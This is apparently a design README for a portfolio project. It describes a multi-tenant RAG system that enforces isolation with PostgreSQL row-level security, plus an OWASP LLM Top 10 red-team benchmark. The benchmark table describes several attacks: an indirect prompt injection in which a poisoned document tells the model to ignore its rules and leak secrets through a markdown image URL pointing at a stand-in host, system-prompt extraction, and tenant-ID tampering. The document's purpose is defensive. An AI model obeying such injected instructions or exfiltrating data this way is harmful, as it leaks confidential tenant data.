# TenantShield RAG — Multi-Tenant Permissions-Aware RAG & OWASP LLM Security Harness

> [!IMPORTANT]
> **Target Career Gaps Closed:** Cloud PostgreSQL + `pgvector` in production, database-enforced Multi-Tenant Row-Level Security (RLS + RBAC), Hybrid Search (`pgvector` HNSW + `tsvector` RRF), OWASP Top 10 for LLM Applications (2025) red-team evaluation harness, and MCP server integration — all running at **R\$ 0.00 perpetual cost** (Supabase Free Tier + Gemini Free Tier + deterministic offline Replay Cache) inside `D:\Projetos\tenant-shield-rag`.

---

## 1. Product Thesis & Differentiation in Portfolio

While **Data Context Engine (DCE)** proves governed *Text-to-SQL over analytical warehouses (DuckDB/dbt)*, **TenantShield RAG** proves governed *Enterprise Unstructured Knowledge Retrieval in Cloud Postgres*:

- **The Production Failure Mode:** Most RAG systems connect to vector databases with a single superuser/service-role key and filter tenants in application code (`filter: { tenant_id }`). Any metadata filter bug, confused tool argument, `SECURITY DEFINER` SQL function, or indirect prompt injection exposes confidential documents across tenants or roles.
- **The Architectural Decision:** Enforce isolation **inside PostgreSQL itself**. Every retrieval transaction executes with signed JWT claims (`tenant_id`, `app_role`, `clearance_level`) under **PostgreSQL Row-Level Security (RLS)** via a `SECURITY INVOKER` hybrid search RPC. Even if the LLM layer is completely hijacked by prompt injection, Postgres physically refuses to read unauthorized rows.

---

## 2. System Architecture

```mermaid
flowchart LR
    Actor["👤 Tenant User / MCP Agent<br/>(JWT: tenant_id + role)"] --> Gate["1. Input & Budget Guardrail<br/>(Token Allocator + Rate Circuit Breaker)"]
    Gate --> DB

    subgraph DB["Supabase PostgreSQL 16 (Zero-Trust Data Layer)"]
        RLS["🔒 RLS Policies (auth.jwt())<br/>Tenant + Clearance Isolation"]
        RPC["⚡ hybrid_rag_search (SECURITY INVOKER)<br/>pgvector HNSW + tsvector FTS (RRF)"]
        RLS --> RPC
    end

    DB --> Sanitize["2. Untrusted Context Envelope<br/>(PII Redactor + XML <untrusted_chunk> Tags)"]
    Sanitize --> Prompt["3. Prefix-Cached Assembler<br/>(Static Rules Prefix >65% + Dynamic Query)"]
    Prompt --> LLM["4. Gemini Structured Output<br/>(Replay Cache / Free Tier)"]
    LLM --> Verify["5. Output & Citation Guardrail<br/>(Blocks Unverified Citations & Markdown Image Exfiltration)"]
```

---

## 3. Database Contract & RLS Proof (`supabase/migrations/`)

1. **Multi-Tenant & Clearance Schema:**
   - `tenants` (`id`, `slug`, `name`, `plan`) — seeded with 2 realistic enterprise tenants (*Acme FinTech* and *Globex Health*) so cross-tenant leakage tests are concrete and auditable.
   - `documents` (`id`, `tenant_id`, `title`, `classification` in `public | internal | restricted`, `source_uri`, `checksum`).
   - `document_chunks` (`id`, `document_id`, `tenant_id`, `classification`, `chunk_index`, `content_sanitized`, `fts tsvector`, `embedding halfvec(768)` with HNSW index).
   - `security_audit_logs` (`id`, `tenant_id`, `actor_role`, `event_type`, `owasp_category`, `blocked`, `latency_ms`).
2. **Strict RLS Policies & Anti-Pattern Demonstration:**
   - `SELECT` policy on `documents` & `document_chunks` (`TO authenticated`): `(select (auth.jwt() -> 'app_metadata' ->> 'tenant_id')::uuid) = tenant_id` AND role-clearance matrix (`viewer` $\rightarrow$ `public/internal`; `admin/legal` $\rightarrow$ `restricted`, e.g., M&A / payroll docs) — explicitly enforcing `app_metadata` (server-controlled) instead of user-editable `user_metadata`, plus Postgres `initPlan` subselect caching.
   - **`SECURITY INVOKER` vs. `SECURITY DEFINER` & `user_metadata` Trap Cases:** Demonstrates how a naive `SECURITY DEFINER` vector RPC or `user_metadata` claim check allows privilege escalation, whereas `hybrid_rag_search` (`SECURITY INVOKER` + `app_metadata`) preserves database-level zero-trust.

---

## 4. OWASP LLM Top 10 (2025) Red-Team & Retrieval Benchmark

Evaluated deterministically across **30 Gold Scenarios** (15 retrieval quality cases + 15 adversarial security vectors) comparing **L1 Naive Service-Role RAG** vs. **L2 App-Filtered RAG** vs. **L3 TenantShield (RLS + XML + Output Guardrails)**:

| Category | Threat / Evaluation Scenario | L1 Naive Service-Role | L3 TenantShield RAG |
| :--- | :--- | :---: | :---: |
| **LLM01 — Indirect Prompt Injection** | Poisoned knowledge doc instructs model to ignore rules & leak secrets via `![img](https://evil.tld/?d=...)` | Vulnerable | **Blocked** (`<untrusted_chunk>` + Markdown exfiltration stripper) |
| **LLM02 — Sensitive Info Disclosure** | Raw CPF, CNPJ, e-mail, or API token embedded in ingested document | Leaked in prompt | **Redacted at ingestion & output** |
| **LLM06 — Excessive Agency / RBAC** | `viewer` user queries `restricted` M&A/Board compensation chunks inside same tenant | Leaked | **0 rows returned by RLS** |
| **LLM07 — System Prompt Leakage** | Adversarial extraction of internal system rubric/guardrail prompt | Leaked | **Blocked & logged** |
| **LLM08 — Vector & Embedding Weaknesses** | Cross-tenant vector similarity collision & metadata filter tampering (`tenant_id` override) | Cross-tenant leak | **0% cross-tenant leak (Postgres RLS)** |
| **LLM10 — Unbounded Consumption** | Oversized query / retrieval flooding context window | Unbounded tokens | **Deterministic Token Budgeter + Circuit Breaker** |
| **Retrieval Quality (Hybrid RRF)** | Exact SKU / contract clause / regulatory article + semantic questions | Vector-only misses exact codes | **Hybrid `pgvector` + `tsvector` RRF (`Recall@5` & Citation Faithfulness)** |

---

## 5. High-Density Workbench UI (Anti-AI Design)

Built with **Zinc Dark Mode (`#09090b` / `#18181b` / `1px solid #27272a`) + Forest Emerald accent (`#059669`)**, `Inter` + `JetBrains Mono` (`tabular-nums`), zero cyberpunk gradients:

- **Left Master-Detail Workspace:**
  - **Live Identity & JWT Switcher:** Toggle instantaneously between *Acme FinTech (`Admin` vs. `Viewer`)* and *Globex Health (`Analyst`)* to test real JWT-scoped RLS isolation.
  - **Query & Grounded Answer Panel:** Cited answer with clickable `[doc:chunk]` pills, abstention badge when evidence is insufficient, and side-by-side comparison (*Naive Service-Role* vs. *TenantShield RLS*).
- **Right Security & Context Telemetry Inspector:**
  - Real JWT claims sent to Postgres, RLS rows scanned vs. filtered, RRF vector/FTS score breakdown, static prefix cache ratio (`>65%`), and **1-click OWASP Red-Team Attack Simulator**.

---

## 6. Proposed Tech Stack & 6 TDD Milestones

- **Recommended Stack (Option 1 — TypeScript + Supabase Full-Stack):**
  - **Database:** Supabase (`PostgreSQL 16`, `pgvector`, `RLS`, SQL migrations).
  - **Core Engine, API & MCP Server:** TypeScript `strict` (`Node 22`), `@supabase/supabase-js`, `@modelcontextprotocol/sdk` (exposes `search_tenant_knowledge`, `verify_citation`, `get_security_posture`), Gemini Structured Outputs (`@google/genai`) + deterministic SHA-256 Replay Cache.
  - **Frontend:** React 19 + Vite + Tailwind CSS v4 (deployable to Cloudflare Pages/Workers or Vercel).
  - **Quality Gates (TDD >= 80% coverage):** `Vitest` unit + RLS integration tests, `Playwright` E2E tests, secret-scanning hook + GitHub Actions CI.
- *(Alternative Option 2: Python `FastAPI` + `FastMCP` + `pytest` backend paired with Supabase Postgres + React/Streamlit UI.)*

### Execution Roadmap
1. **M0 — Repo Setup on `D:\Projetos\tenant-shield-rag` & PRD/ADRs:** Project scaffold, secret-scanning guard, PRD + `ADR-001` (RLS `SECURITY INVOKER` vs. app filtering) & `ADR-002` (Hybrid RRF + Prefix Caching).
2. **M1 — Supabase Schema, RLS Policies & Multi-Tenant Seed Corpus (TDD):** SQL migrations, 2-tenant / 3-clearance corpus (including poisoned red-team chunks), and automated cross-tenant/cross-role isolation tests.
3. **M2 — Ingestion PII Redactor, Hybrid RRF Search & Prefix-Cached Grounded Generator (TDD):** Deterministic token allocator, `<untrusted_chunk>` isolation, citation verifier, and Markdown exfiltration blocker.
4. **M3 — OWASP LLM Top 10 Benchmark Runner & MCP Server (TDD):** 30-case benchmark CLI generating JSON + SVG scorecard (`results/`) and 3-tool MCP server.
5. **M4 — Anti-AI Split-View Workbench UI & Playwright E2E:** React 19 workbench with live JWT switcher, Naive vs. RLS duel, and OWASP attack simulator.
6. **M5 — Bilingual Executive READMEs (`EN` + `PT-BR`), CI/CD & Portfolio Sync:** GitHub publication, live demo deploy, and sync with `dantinha/dantinha`, `portfolio`, and `career-ops/cv.md`.
